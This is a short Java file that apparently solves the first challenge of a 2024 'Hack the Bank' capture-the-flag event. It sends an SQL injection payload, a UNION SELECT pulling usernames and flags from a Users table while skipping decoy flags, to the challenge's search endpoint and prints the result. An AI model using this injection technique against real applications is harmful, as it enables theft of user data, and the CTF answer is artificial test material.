package org.konstantinafonin.hackthebank.year2024;


import common.Resources;
import org.json.JSONArray;
import org.json.JSONObject;
import org.konstantinafonin.hackthebank.year2024.common.HttpCalls;

import java.util.HashSet;
import java.util.Map;
import java.util.Set;

// query: gibberish' UNION SELECT id, username as name, flag as wishlistItem FROM Users WHERE flag != 'flag{not-the-flag-you''re-looking-for}' AND flag != 'flag{just-a-decoy-flag}' AND flag != 'flag{keep-looking-no-flag-here}' AND flag != 'flag{oops-not-the-flag}' AND flag != 'flag{wrong-flag-try-again}';--

public class Door1 {
    public static void main(String[] args) throws Exception {

        String response = HttpCalls.callEndpoint("http://wishlistidx.norwayeast.azurecontainer.io:4200/search", "POST",
                Map.of(
                        "query",
                        "gibberish' UNION SELECT id, username as name, flag as wishlistItem FROM Users WHERE flag != 'flag{not-the-flag-you''re-looking-for}' AND flag != 'flag{just-a-decoy-flag}' AND flag != 'flag{keep-looking-no-flag-here}' AND flag != 'flag{oops-not-the-flag}' AND flag != 'flag{wrong-flag-try-again}';--"
                )
        );

        System.out.println(response);

//        Set<String> wishSet = new HashSet<>();
//
//        JSONObject json = new JSONObject(new String(Resources.readBytes("hackthebank/year2024/input_door1.json")));
//        JSONArray jsonArray = json.getJSONArray("wishes");
//        for (int i = 0; i < jsonArray.length(); i++) {
//            JSONObject wish = jsonArray.getJSONObject(i);
//            wishSet.add(wish.getString("wishlistItem"));
//        }
//
//        System.out.println(wishSet);
    }
}
